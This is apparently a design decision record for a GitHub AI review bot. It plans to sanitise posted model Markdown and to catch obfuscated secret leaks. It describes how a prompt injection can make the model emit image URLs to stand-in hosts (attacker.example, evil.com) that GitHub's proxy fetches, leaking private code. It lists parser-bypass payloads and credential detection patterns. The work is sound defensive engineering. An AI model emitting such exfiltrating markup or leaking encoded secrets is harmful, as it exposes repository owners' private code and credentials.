# Sanitise posted model Markdown and strengthen the secret leak guard

- **Status:** accepted (2026-12-11). Tracker: [#11](https://github.com/niway-dev/wachiman/issues/11).
- **Docs updated on ship:** [review comment](../features/review-comment.md#decisions), [model providers](../features/providers.md#decisions), [architecture invariants](../architecture.md#invariants), [SECURITY.md](../../SECURITY.md), [Claude Code provider](../providers/claude-code.md).

## Summary (one minute)

HTML comments (`<!--`, `-->`) and `<details>` tags in model output are already defused by `neutralise` and `defuseDetails`, and `test/provider-isolation.test.ts` already includes a $0 Linux `/proc/self/environ` isolation test. Three concrete gaps from [#11](https://github.com/niway-dev/wachiman/issues/11) remain on text posted to GitHub:

1. **Image exfiltration:** a prompt injection can make the model emit `![alt](https://attacker.example/?d=...)` or `<img src=...>`. GitHub's Camo proxy fetches image URLs automatically when anyone views the pull request, exfiltrating private repository contents without any network tool in the agent.
2. **Unescaped `@mentions`:** model text can ping arbitrary people or trigger other bots (`@dependabot`, `@org/team`) outside code blocks.
3. **Narrow secret check:** `leaksSecret` checks only the literal provider key/token and `sk-ant-` / `sk-` shapes. It misses obfuscated forms (base64, hex, URL-encoded, reversed, or split across lines/separators) of configured environment secrets (`ANTHROPIC_API_KEY`, `CLAUDE_CODE_OAUTH_TOKEN`, `OPENAI_API_KEY`, `GH_TOKEN`, `GITHUB_TOKEN`, `TYPESAFE_API_KEY`, `WACHIMAN_LEDGER_TOKEN`, `ACTIONS_ID_TOKEN_REQUEST_TOKEN`) as well as common repository credential patterns (`ghp_`, `ghs_`, `gho_`, `ghu_`, `ghr_`, `github_pat_`, `AKIA`/`ASIA`, PEM private keys, Slack `xox*-`, Google `AIza`).

This change adds code-aware GitHub Markdown sanitisation (`sanitiseMarkdown`), a two-layer outgoing secret guard (hard refusal for real environment secrets and provider API key shapes, `[REDACTED]` redaction for generic credential shapes), and runs the $0 `/proc/self/environ` harness on Linux to record the verified version in docs.

## What changes

| Surface | Today | After |
| --- | --- | --- |
| Markdown images & media HTML tags in posted model text | Rendered as live `<img>` (Camo fetches external URLs) | Defused unconditionally with U+200B (`!` + ZWSP + `[`, `<` + ZWSP + `img`/`image`/`picture`/`source`/`svg`/`video`/`audio`/`iframe`/`embed`/`object`/`input`) so parser differentials cannot bypass it |
| Normal Markdown links `[text](url)` | Kept as written | Kept as written (requires human click; useful for docs/RFC citations) |
| `@mentions` in posted model prose | Live GitHub pings | Defused unconditionally outside words and dotted-host `http(s)://` URLs (`@\u200bname`, plus HTML entities `&#64;`/`&#x40;`/`&commat;`) |
| Configured env secrets (literal or obfuscated) | Only literal provider key/token + `sk-ant-`/`sk-` | Refuses to post (throws; nothing posted) on literal, reversed, 3-alignment base64/base64url, hex, percent-encoded, whitespace-split, or non-alphanumeric-split forms of all configured engine/provider secrets |
| Generic credential shapes (`ghp_`, `ghs_`, `github_pat_`, `AKIA`, PEM private keys, `xox*-`, `AIza`) | Posted as written | Redacted to `[REDACTED]` after the hard-refusal env check passes, skipping engine HTML comment markers |
| Refusal / not-reviewed notices (`sendNotice`) | `refuseLeak` not called on provider error text | Checked with `refuseLeak` and generic-secret redaction before posting |
| Linux `/proc/self/environ` isolation check | Listed as unverified in `SECURITY.md` and `docs/providers/claude-code.md` | Verified with the $0 mock harness against local Claude Code binary and recorded with exact tested version |

## Decisions

| # | Decision | Why | Reopen when | Lands in |
| --- | --- | --- | --- | --- |
| 1 | Defuse Markdown images (`![` -> `!\u200b[`) and media/embed HTML tags (`<img`, `<image>`, `<picture>`, `<source>`, `<svg>`, `<video>`, `<audio>`, `<iframe>`, `<embed>`, `<object>`, `<input>` -> `<\u200b...`) unconditionally (including inside code blocks/spans); keep normal `[text](url)` links | Your call (amended after verifier found 7 parser-differential bypasses). Unconditional ZWSP insertion closes every GFM code-span/fence differential and keeps visual code rendering readable; trade-off is that copied code containing `![` or `<img` carries U+200B. Normal links require a click and are useful for citing docs/RFCs. Rejected: emulating cmark-gfm's parser; stripping all external links | Copied code with U+200B causes friction or a phishing link causes an incident | `docs/features/review-comment.md` |
| 2 | Defuse `@mentions` unconditionally outside words and dotted-host `http(s)://` URLs by inserting U+200B after `@` (and after `&#64;` / `&#x40;` / `&commat;`), matching `src/fidelity/inert.ts` | Source: owner approved (extended to `&commat;` and dotted-host URL check after verifier review). Prevents accidental pings and bot-trigger chains while keeping emails (`a@b.com`), `member@sha`, workflow refs (`review.yml@v1`), and real URLs containing `@` intact. Rejected: wrapping mentions in backticks; skipping code blocks (parser differentials) | GitHub strips U+200B before mention parsing | `docs/features/review-comment.md` |
| 3 | Keep `neutralise()` for HTML comments only; add `sanitiseMarkdown()` for GitHub Markdown posting surfaces | Your call. Terminal/agent-prompt sinks and the memory-proposal HTML-comment check (`neutralise(shown) !== shown`) should not gain invisible U+200B characters. Rejected: mutating `neutralise()` globally | All sinks need mention/image sanitisation | `docs/features/review-comment.md` |
| 4 | Two-layer secret guard: **hard refuse** (abort post) for real configured env secrets (literal + obfuscated) and provider key shapes (`sk-ant-`, `sk-`); **redact (`[REDACTED]`)** for generic credential patterns (`ghp_`, `ghs_`, `gho_`, `ghu_`, `ghr_`, `github_pat_`, `AKIA`/`ASIA`, PEM private keys, `xox*-`, `AIza`), running hard refusal strictly *before* redaction | Source: owner approved. If a runner secret (including `GH_TOKEN`, `TYPESAFE_API_KEY`, `WACHIMAN_LEDGER_TOKEN`, `ACTIONS_ID_TOKEN_REQUEST_TOKEN`) leaks, the job must refuse to post; if a diff contains a dummy `ghp_...` test token that the model quotes, redacting preserves the review instead of dropping it. Rejected: aborting on all generic patterns (false positives on test fixtures) | A false positive redacts non-secret text or a consumer requests hard refusal for generic shapes | `docs/features/providers.md` |
| 5 | Obfuscation checks apply to configured secrets of length ≥ 12 (3-alignment base64/base64url, hex including colon/space-separated, reversed, percent-/`\xNN`/`\uXXXX`-decoded, whitespace-stripped, and alphanumeric-only) | Your call. Catches encoding, reversal, and line/punctuation splitting with near-zero false positives and O(n) runtime. Short dummy test values (< 12 chars) still match literally in `leaksKey` without spurious stripped matches. Rejected: entropy-based secret scanning (high false positives on hashes/SHAs) | A realistic secret is shorter than 12 chars or a new encoding bypass appears | `docs/features/providers.md` |
| 6 | Release strategy: `release: direct` (single PR) | Security hardening on outgoing text; preserves existing golden fixtures byte for byte and requires no config change | — | — |

## Acceptance criteria

- **AC1 (Images defused):** In review bodies, inline findings, thread replies, and on-demand `/wachiman` answers, Markdown image openers (`![alt](url)`, `![](url)`, `![alt][ref]`, `[![alt](img)](link)`, `\\![alt](url)`) and HTML media/embed tags (`<img>`, `<image>`, `<picture>`, `<source>`, `<svg>`, `<video>`, `<audio>`, `<iframe>`, `<embed>`, `<object>`, `<input>`, any case or whitespace/slash before attributes) are defused unconditionally with U+200B (including inside code blocks/spans and parser-differential constructs) so GitHub does not render or auto-fetch them.
- **AC2 (Normal links preserved):** Normal Markdown links `[docs](https://developer.mozilla.org/...)` and dotted-host URLs containing `@` (e.g. `https://www.npmjs.com/package/@clack/prompts`) stay intact and clickable, while fake non-dotted URLs (`https://(@admin`, `https://x/@admin`) cannot shield a `@mention`.
- **AC3 (`@mentions` defused):** `@user` and `@org/team` (and `&#64;user` / `&#x40;user` / `&commat;user`) outside words (emails `user@example.com`, sibling refs `member@sha:path:line`, workflow refs `review.yml@v1`) and dotted-host URLs are defused unconditionally with U+200B.
- **AC4 (Obfuscated env secrets refused):** `leaksKey` (Claude Code and Codex) and `refuseLeak` (covering `ANTHROPIC_API_KEY`, `CLAUDE_CODE_OAUTH_TOKEN`, `OPENAI_API_KEY`, `GH_TOKEN`, `GITHUB_TOKEN`, `TYPESAFE_API_KEY`, `WACHIMAN_LEDGER_TOKEN`, `ACTIONS_ID_TOKEN_REQUEST_TOKEN`) detect and refuse to post literal, reversed, base64/base64url (at all 3 byte alignments, standalone or embedded), hex (upper/lower), percent-encoded, whitespace-split, and non-alphanumeric-split forms of configured secrets.
- **AC5 (Generic credentials redacted after hard refusal):** Non-environment credentials matching GitHub token shapes (`ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`, `github_pat_`), AWS access keys (`AKIA`/`ASIA`), PEM private keys, Slack tokens (`xox*-`), or Google API keys (`AIza`) are replaced with `[REDACTED]` before posting to GitHub (review body, inline comments, thread replies, on-demand answers, refusal notices), without touching engine HTML comment markers (`<!-- wachi:... -->`). When the value equals a real configured env secret (e.g. `GH_TOKEN`), AC4 fires first and aborts posting.
- **AC6 (Golden fixtures & memory proposals intact):** Existing review-format golden tests (`src/review-format/render.test.ts`) pass unchanged, and memory proposals (`renderProposal` / `candidateFromShown`) keep valid digests (a proposal containing a generic credential is dropped rather than silently mutated to a broken digest).
- **AC7 (`/proc/self/environ` verified):** `WACHI_PROVIDER_ISOLATION=1` runs `test/provider-isolation.test.ts` on Linux against the installed Claude Code binary, passes `denies Read of /proc on Linux`, and `SECURITY.md` + `docs/providers/claude-code.md` record the verified result and exact tested binary version (without overclaiming for untested versions).
- **AC8 (All tests, lint, typecheck, and shard checks pass):** Full test suite, `bun run check`, `bun run lint`, `bun run fmt:check`, and `bun scripts/test-shard.ts --check` pass cleanly.

## Failures this must protect against

- Unclosed backtick before an image or mention (`` ` ![](https://evil.com/x) @admin ``): must still be sanitised as prose.
- Backslash-escaped prefix before an image (`\\![alt](https://evil.com/x)`): even backslash count is a live image in CommonMark and must be defused.
- HTML comment or `<details>` inside or around an image tag: both HTML comments and `<img` must be defused.
- Base64 of `prefix + SECRET + suffix` (non-zero byte alignment): 3-alignment check catches the inner aligned chunk.
- `GH_TOKEN` leaked verbatim in a finding body: must trigger hard refusal (throw, post nothing), NOT silent `[REDACTED]`.
- ReDoS on pathological inputs (long runs of spaces, backticks, `!`, `@`, or `<`): all scanners and regexes must run in linear time.
- Engine receipt/state markers (`<!-- wachi:receipt ... -->`): must never be altered by generic secret redaction.

## Out of scope

- Blocking or allowlisting normal external `[text](url)` links.
- Entropy-based secret scanning of arbitrary repository strings.
- Adding external dependencies.
- Changes to `wachiman local` terminal or agent-prompt sinks (beyond `leaksSecret` improvements shared through the provider adapter).
